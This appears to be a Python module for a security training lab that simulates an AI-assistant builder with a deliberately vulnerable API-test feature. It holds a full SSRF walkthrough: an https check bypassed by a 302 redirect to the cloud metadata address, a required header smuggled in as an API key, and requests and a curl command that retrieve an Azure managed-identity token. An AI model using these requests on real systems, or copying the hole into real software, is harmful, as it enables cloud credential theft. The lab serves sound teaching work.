"""Novasynth Studio - build custom AI assistants that can call your APIs."""

import json

import core
from core import esc, html_resp, json_resp, redirect, now, ago

KEY = "novasynth"
NAME = "Novasynth Studio"
PORT = 8310
THEME = "novasynth"
SERVER = "envoy"
TAGLINE = "AI assistant builder - https-only allowlist beaten by a redirect"
COOKIE = "nv_session"

SOLUTION = {
    "title": "The action schema is restricted to https, and a 302 walks past that; the "
             "header the metadata service demands is smuggled in as an API key.",
    "severity": "high",
    "cwe": "CWE-918 Server-Side Request Forgery",
    "source": "https://infosecwriteups.com/when-gpts-call-home-exploiting-ssrf-in-"
              "chatgpts-custom-actions-5df9df27dbe9",
    "accounts": [("v.arden@mailbox.test", "Builder (you)")],
    "root_cause":
        "<p>Actions let an assistant call an API you describe with an OpenAPI schema. "
        "Two controls stand between that and request forgery, and each is defeated by "
        "something the product itself offers.</p>"
        "<p>The scheme check runs once, against the URL in the schema. It requires "
        "https, which does rule out the metadata service - metadata endpoints are plain "
        "HTTP. But the client follows redirects and nothing revalidates where it lands, "
        "so an https URL that answers <code>302 Location: http://169.254.169.254/</code> "
        "satisfies the check and reaches the target anyway.</p>"
        "<p>The header check is the more interesting half. Azure's metadata service "
        "refuses any request without <code>Metadata: true</code>, and the schema editor "
        "explicitly refuses custom headers - somebody thought about this. But the "
        "authentication panel next to it will attach an API key under <em>any header "
        "name you type</em>. Two features, each reasonable, and between them a "
        "restriction that is not actually enforced.</p>",
    "code":
        "# apps/novasynth.py  ->  test_action()\n"
        "if scheme != \"https\":\n"
        "    return {\"error\": \"Server URL must use https\"}   # checked once, hop 0 only\n"
        "\n"
        "headers = {\"user-agent\": UA}\n"
        "if auth.get(\"type\") == \"api_key\":\n"
        "    headers[auth[\"header\"]] = auth[\"value\"]         # any header name you like\n"
        "\n"
        "f = core.vfetch(url, NET, max_redirects=3, headers=headers)  # no revalidation",
    "steps": [
        "Create an assistant and open <b>Actions</b>. The editor takes an OpenAPI "
        "schema; the sample is a weather API. <b>Test</b> calls the operation and shows "
        "you the raw response, which is what makes this worth attacking - whatever the "
        "server fetches, you read.",
        "Point the schema's <code>servers[0].url</code> at "
        "<code>http://169.254.169.254</code>. Refused: <i>Server URL must use https</i>. "
        "Metadata services do not speak TLS, so that is a real obstacle.",
        "Use a redirector. On Pingwire (port 8320) set the response to <b>302</b> with "
        "Location <code>http://169.254.169.254/metadata/instance?api-version=2021-02-01</code>, "
        "then set the schema server to <code>https://&lt;id&gt;.oast.pingwire.test</code>. "
        "The scheme check passes and the client follows the redirect.",
        "The response is not what you wanted: <i>Required metadata header not specified "
        "or not correct. Please include Metadata: true.</i> That error is worth "
        "celebrating - it means you reached Azure IMDS. You are one header away.",
        "Add the header through the schema and it is refused: <i>custom headers are not "
        "permitted in an action schema</i>. So use the other door. In "
        "<b>Authentication</b> choose <b>API key</b>, set the header name to "
        "<code>Metadata</code> and the value to <code>true</code>. Test again - the "
        "instance document comes back: subscription id, resource group, VM size.",
        "Now take the identity. Repoint the listener at "
        "<code>http://169.254.169.254/metadata/identity/oauth2/token?"
        "resource=https://management.azure.com/&amp;api-version=2021-02-01</code> and "
        "test once more. The response carries a bearer token for the Azure management "
        "API, issued to the managed identity the action runner uses.",
    ],
    "requests": [
        ("Refused - schemes are checked",
         "POST /api/v1/actions/test HTTP/1.1\nHost: 127.0.0.1.nip.io:8310\n"
         "Content-Type: application/json\nCookie: nv_session=<session>\n\n"
         "{\"server\":\"http://169.254.169.254\",\"path\":\"/metadata/instance\"}"),
        ("Point the listener at IMDS (Pingwire, port 8320)",
         "POST /api/config HTTP/1.1\nHost: 127.0.0.1.nip.io:8320\n"
         "Content-Type: application/json\n\n"
         "{\"id\":\"YOURID\",\"mode\":\"302\",\"location\":"
         "\"http://169.254.169.254/metadata/instance?api-version=2021-02-01\"}"),
        ("Through the redirect - reaches IMDS, missing the header",
         "POST /api/v1/actions/test HTTP/1.1\nHost: 127.0.0.1.nip.io:8310\n"
         "Content-Type: application/json\nCookie: nv_session=<session>\n\n"
         "{\"server\":\"https://YOURID.oast.pingwire.test\",\"path\":\"/\"}"),
        ("Smuggle the header as an API key",
         "POST /api/v1/actions/test HTTP/1.1\nHost: 127.0.0.1.nip.io:8310\n"
         "Content-Type: application/json\nCookie: nv_session=<session>\n\n"
         "{\"server\":\"https://YOURID.oast.pingwire.test\",\"path\":\"/\","
         "\"auth\":{\"type\":\"api_key\",\"header\":\"Metadata\",\"value\":\"true\"}}"),
        ("The management token",
         "# first repoint the listener at\n"
         "#   http://169.254.169.254/metadata/identity/oauth2/token"
         "?resource=https://management.azure.com/&api-version=2021-02-01\n"
         "curl -s http://127.0.0.1.nip.io:8310/api/v1/actions/test "
         "-b 'nv_session=<session>' -H 'Content-Type: application/json' \\\n"
         "  -d '{\"server\":\"https://YOURID.oast.pingwire.test\",\"path\":\"/\","
         "\"auth\":{\"type\":\"api_key\",\"header\":\"Metadata\",\"value\":\"true\"}}'"),
    ],
    "impact":
        "<p>Any user who can build an assistant - the entry-level paid tier - gets a "
        "bearer token for the managed identity that the action runner executes as, and "
        "read access to the instance document behind it: subscription id, resource "
        "group, network layout. What that token is worth depends entirely on the "
        "identity's role assignments, which is exactly why the metadata service is worth "
        "protecting with more than a scheme check.</p>",
    "fix":
        "<p>The patched build revalidates every hop rather than only the URL you "
        "submitted: a redirect into a reserved range, or into a scheme the schema was "
        "not allowed to declare, is refused wherever it appears in the chain. The "
        "authentication panel is also constrained to header names that can carry a "
        "credential - <code>Authorization</code>, <code>X-Api-Key</code> and friends - so "
        "it can no longer be used to set arbitrary request headers. Requiring IMDSv2 on "
        "the runner would have blocked this independently.</p>",
}

TOKEN = {
    "access_token": "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6Ii1LSTNROW5OUjdiUm9meG"
                    "1lWm9YcWJIWkdldyIsImtpZCI6Ii1LSTNROW5OUjdiUm9meG1lWm9YcWJIWkdldyJ9"
                    ".eyJhdWQiOiJodHRwczovL21hbmFnZW1lbnQuYXp1cmUuY29tLyIsImlzcyI6Imh0",
    "client_id": "3f9d21c0-4b8e-4a17-9c62-7d5e19a4b108",
    "expires_in": "86399",
    "expires_on": "1786041722",
    "resource": "https://management.azure.com/",
    "token_type": "Bearer",
}

NET = {
    "hosts": {"api.open-meteo.test": "93.184.216.34"},
    "services": {
        "169.254.169.254:80": core.azure_imds(TOKEN),
        "93.184.216.34:443": core.static_service({
            "/v1/forecast": '{"latitude":51.5,"longitude":-0.12,'
                            '"current":{"temperature_2m":17.4,"wind_speed_10m":11.2}}',
        }, not_found_body='{"error":true,"reason":"not found"}'),
    },
}

SAMPLE_SCHEMA = """{
  "openapi": "3.1.0",
  "info": { "title": "Weather", "version": "1.0.0" },
  "servers": [ { "url": "https://api.open-meteo.test" } ],
  "paths": {
    "/v1/forecast": {
      "get": {
        "operationId": "getForecast",
        "summary": "Current temperature for a location",
        "parameters": [
          { "name": "latitude",  "in": "query", "schema": { "type": "number" } },
          { "name": "longitude", "in": "query", "schema": { "type": "number" } }
        ]
      }
    }
  }
}"""

UA = "Novasynth-Actions/1.2 (+https://novasynth.studio/actions)"

SAFE_AUTH_HEADERS = ("authorization", "x-api-key", "api-key", "x-auth-token")


def parse_schema(text):
    """Pull the server URL, the first path and any header parameters out of an
    OpenAPI document."""
    try:
        doc = json.loads(text or "{}")
    except ValueError as e:
        return None, "Schema is not valid JSON: %s" % e
    servers = doc.get("servers") or []
    if not servers or not isinstance(servers, list):
        return None, "Schema must declare at least one server."
    url = (servers[0] or {}).get("url", "")
    paths = list((doc.get("paths") or {}).keys())
    header_params = []
    for pth, ops in (doc.get("paths") or {}).items():
        for op in (ops or {}).values():
            for prm in (op or {}).get("parameters", []) or []:
                if (prm or {}).get("in") == "header":
                    header_params.append(prm.get("name", "?"))
    if header_params:
        return None, ("Custom headers are not permitted in an action schema (%s). "
                      "Use the Authentication panel instead."
                      % ", ".join(header_params))
    return {"url": url, "paths": paths, "title": (doc.get("info") or {}).get("title", "")}, ""


def test_action(server, path, auth):
    scheme, host, port, _p = core.split_url(server)
    if scheme != "https":
        return {"ok": False,
                "error": "Server URL must use https. '%s' was rejected." % server}, 400
    if not host:
        return {"ok": False, "error": "Server URL has no host."}, 400

    headers = {"user-agent": UA, "accept": "application/json"}
    auth = auth or {}
    if auth.get("type") == "api_key":
        name = (auth.get("header") or "").strip()
        if name:
            if core.fixed(KEY) and name.lower() not in SAFE_AUTH_HEADERS:
                return {"ok": False,
                        "error": "An API key may only be sent as one of: %s."
                                 % ", ".join(SAFE_AUTH_HEADERS)}, 400
            headers[name] = auth.get("value", "")

    target = server.rstrip("/") + (path if path.startswith("/") else "/" + path)

    def _gate(u, h, ip, hop):
        if not core.fixed(KEY):
            return None                    # shipped: hop 0 was checked, that is all
        s, _h, _p2, _pa = core.split_url(u)
        if core.is_private(ip or ""):
            return "destination is in a reserved range"
        if s != "https":
            return "redirect to a non-https destination"
        return None

    f = core.vfetch(target, NET, timeout=6.0, max_redirects=3, on_hop=_gate,
                    headers=headers, source=NAME)
    if f.error == "blocked":
        return {"ok": False, "error": "Action call blocked: " + f.detail}, 400
    if f.error:
        return {"ok": False, "error": f.detail or f.error,
                "chain": f.hops}, 502
    return {"ok": True, "status": f.status, "content_type": f.ctype,
            "chain": f.hops, "elapsed_ms": int(f.elapsed * 1000),
            "response": f.body[:6000]}, 200


def seed():
    t = now()
    return {
        "users": {"v.arden@mailbox.test": {
            "id": "usr_nv7741", "name": "Vera Arden", "email": "v.arden@mailbox.test",
            "pw": core.PASSWORD, "plan": "Studio Pro", "joined": t - 88 * 86400}},
        "assistants": [
            {"id": "asst_4d91", "name": "Site Survey Helper",
             "desc": "Answers questions about survey reports and weather windows.",
             "actions": 1, "runs": 2104, "updated": t - 3600},
            {"id": "asst_7c02", "name": "Tender Reader",
             "desc": "Summarises tender documents and flags unusual clauses.",
             "actions": 0, "runs": 418, "updated": t - 4 * 86400},
        ],
        "schema": SAMPLE_SCHEMA,
        "auth": {"type": "none", "header": "", "value": ""},
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


HEAD = """<style>
.nv-top{height:58px;display:flex;align-items:center;gap:22px;padding:0 24px;
 border-bottom:1px solid var(--border);background:#0b0b11}
.nv-b{font-weight:700;font-size:16px;letter-spacing:-.01em}
.nv-b i{color:#19e6c1;font-style:normal}
.nv-top a{color:var(--muted);font-size:13.5px}
.nv-top a.on,.nv-top a:hover{color:var(--text);text-decoration:none}
.nv-card{background:linear-gradient(180deg,#12121c,#0e0e16);border:1px solid var(--border);
 border-radius:12px}
.nv-out{background:#050508;border:1px solid var(--border);border-radius:10px;
 padding:13px 15px;font-family:'JetBrains Mono',monospace;font-size:12px;
 white-space:pre-wrap;word-break:break-word;max-height:360px;overflow:auto}
.nv-tab{display:flex;gap:6px;margin:0 0 14px}
.nv-tab span{padding:5px 13px;border-radius:999px;border:1px solid var(--border);
 font-size:12.5px;color:var(--muted)}
.nv-tab span.on{color:#05100d;background:#19e6c1;border-color:#19e6c1;font-weight:650}
</style>"""


def _shell(me, active, title, inner):
    nav = [("/", "Assistants"), ("/actions", "Actions"), ("/usage", "Usage")]
    links = "".join("<a class=\"" + ("on" if h == active else "") + "\" href=\"" + h
                    + "\">" + l + "</a>" for h, l in nav)
    body = ("<div class=\"nv-top\"><span class=\"nv-b\">novasynth<i>.</i>studio</span>"
            + links + "<div class=\"grow\"></div><span class=\"small\">"
            + esc(me["plan"]) + "</span><div class=\"avatar\">"
            + esc(core.initials(me["name"])) + "</div>"
            "<a class=\"small\" href=\"/logout\">Sign out</a></div>"
            "<div class=\"wrap\">" + inner + "</div>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\"><div style=\"text-align:center;margin:0 0 22px\">"
            "<div class=\"nv-b\" style=\"font-size:26px\">novasynth<i>.</i>studio</div>"
            "<div class=\"small\">Assistants that can actually do things</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card nv-card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>Email</label>"
            "<input class=\"input\" name=\"email\" autofocus></div>"
            "<div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\"></div>"
            "<button class=\"btn wide\">Continue</button></form></div></div></div>")
    return html_resp(core.page(_M, "Sign in - " + NAME, body, HEAD))


def handle(req):
    db, p = _db(), req.path

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if _me(req) else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("That did not work. Check your details and try again.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/login"), COOKIE)

    me = _me(req)
    if not me:
        return redirect("/login")

    if p == "/api/v1/actions/validate" and req.method == "POST":
        parsed, err = parse_schema(req.data().get("schema", ""))
        if err:
            return json_resp({"ok": False, "error": err}, 400)
        return json_resp({"ok": True, "server": parsed["url"], "paths": parsed["paths"],
                          "title": parsed["title"]})

    if p == "/api/v1/actions/test" and req.method == "POST":
        d = req.data()
        server = (d.get("server") or "").strip()
        path = (d.get("path") or "/").strip()
        auth = d.get("auth") or {}
        if not server:
            parsed, err = parse_schema(d.get("schema", ""))
            if err:
                return json_resp({"ok": False, "error": err}, 400)
            server = parsed["url"]
            if not path or path == "/":
                path = (parsed["paths"] or ["/"])[0]
        body, code = test_action(server, path, auth)
        return json_resp(body, code)

    if p == "/actions":
        if req.method == "POST":
            db["schema"] = req.f("schema", db["schema"])
            db["auth"] = {"type": req.f("auth_type", "none"),
                          "header": req.f("auth_header", "").strip(),
                          "value": req.f("auth_value", "")}
            return redirect("/actions")
        a = db["auth"]
        opts = "".join("<option value=\"" + v + "\""
                       + (" selected" if a["type"] == v else "") + ">" + lbl + "</option>"
                       for v, lbl in [("none", "None"), ("api_key", "API key"),
                                      ("oauth", "OAuth")])
        inner = ("<h1>Actions</h1>"
                 "<p class=\"small\">Describe an API with an OpenAPI schema and your "
                 "assistant can call it. Use <b>Test</b> to check the connection before "
                 "you publish.</p>"
                 "<div class=\"nv-tab\"><span class=\"on\">Schema</span>"
                 "<span>Privacy policy</span><span>Consequential flags</span></div>"
                 "<form method=\"post\"><div class=\"grid g2\">"
                 "<div class=\"card nv-card\"><div class=\"card-h\">Schema</div>"
                 "<div class=\"card-b\"><textarea name=\"schema\" id=\"s\" rows=\"18\">"
                 + esc(db["schema"]) + "</textarea></div></div>"
                 "<div><div class=\"card nv-card\"><div class=\"card-h\">Authentication"
                 "</div><div class=\"card-b\">"
                 "<div class=\"field\"><label>Type</label>"
                 "<select name=\"auth_type\" id=\"at\">" + opts + "</select></div>"
                 "<div class=\"field\"><label>Header name</label>"
                 "<input class=\"input mono\" name=\"auth_header\" id=\"ah\" value=\""
                 + esc(a["header"]) + "\" placeholder=\"Authorization\"></div>"
                 "<div class=\"field\"><label>Value</label>"
                 "<input class=\"input mono\" name=\"auth_value\" id=\"av\" value=\""
                 + esc(a["value"]) + "\"></div>"
                 "<div class=\"tiny\">Sent with every call your assistant makes. "
                 "Never shown to the model.</div></div></div>"
                 "<div class=\"card nv-card\"><div class=\"card-b\">"
                 "<div class=\"field\"><label>Operation path to test</label>"
                 "<input class=\"input mono\" id=\"pp\" value=\"/v1/forecast\"></div>"
                 "<div class=\"flex\"><button class=\"btn\">Save</button>"
                 "<button class=\"btn ghost\" type=\"button\" onclick=\"nvtest()\">"
                 "Test</button></div></div></div></div></div></form>"
                 "<div class=\"card nv-card\" id=\"o\" style=\"display:none\">"
                 "<div class=\"card-h\">Test response</div><div class=\"card-b\">"
                 "<div class=\"nv-out\" id=\"ob\"></div></div></div>"
                 "<script>function nvtest(){var o=document.getElementById('o'),"
                 "b=document.getElementById('ob');o.style.display='';"
                 "b.textContent='calling...';"
                 "fetch('/api/v1/actions/test',{method:'POST',"
                 "headers:{'Content-Type':'application/json'},"
                 "body:JSON.stringify({schema:document.getElementById('s').value,"
                 "path:document.getElementById('pp').value,"
                 "auth:{type:document.getElementById('at').value,"
                 "header:document.getElementById('ah').value,"
                 "value:document.getElementById('av').value}})})"
                 ".then(function(r){return r.text()}).then(function(t){b.textContent=t});}"
                 "</script>")
        return _shell(me, "/actions", "Actions", inner)

    if p == "/usage":
        inner = ("<h1>Usage</h1><div class=\"grid g3\">"
                 "<div class=\"card nv-card stat\"><div class=\"k\">Runs this month</div>"
                 "<div class=\"v\">2,522</div></div>"
                 "<div class=\"card nv-card stat\"><div class=\"k\">Action calls</div>"
                 "<div class=\"v\">1,188</div></div>"
                 "<div class=\"card nv-card stat\"><div class=\"k\">Plan</div>"
                 "<div class=\"v\" style=\"font-size:18px\">Studio Pro</div></div>"
                 "</div>")
        return _shell(me, "/usage", "Usage", inner)

    if p == "/":
        cards = "".join("<div class=\"card nv-card\"><div class=\"card-b\">"
                        "<b>" + esc(a["name"]) + "</b>"
                        "<p class=\"small\" style=\"margin:6px 0 10px\">"
                        + esc(a["desc"]) + "</p>"
                        "<div class=\"tiny\">" + str(a["actions"]) + " action(s) &middot; "
                        + format(a["runs"], ",") + " runs &middot; edited "
                        + ago(a["updated"]) + "</div>"
                        "<div style=\"margin-top:11px\">"
                        "<a class=\"btn sm ghost\" href=\"/actions\">Configure</a>"
                        "</div></div></div>" for a in db["assistants"])
        inner = ("<h1>Assistants</h1><div class=\"grid g2\">" + cards + "</div>")
        return _shell(me, "/", "Assistants", inner)

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
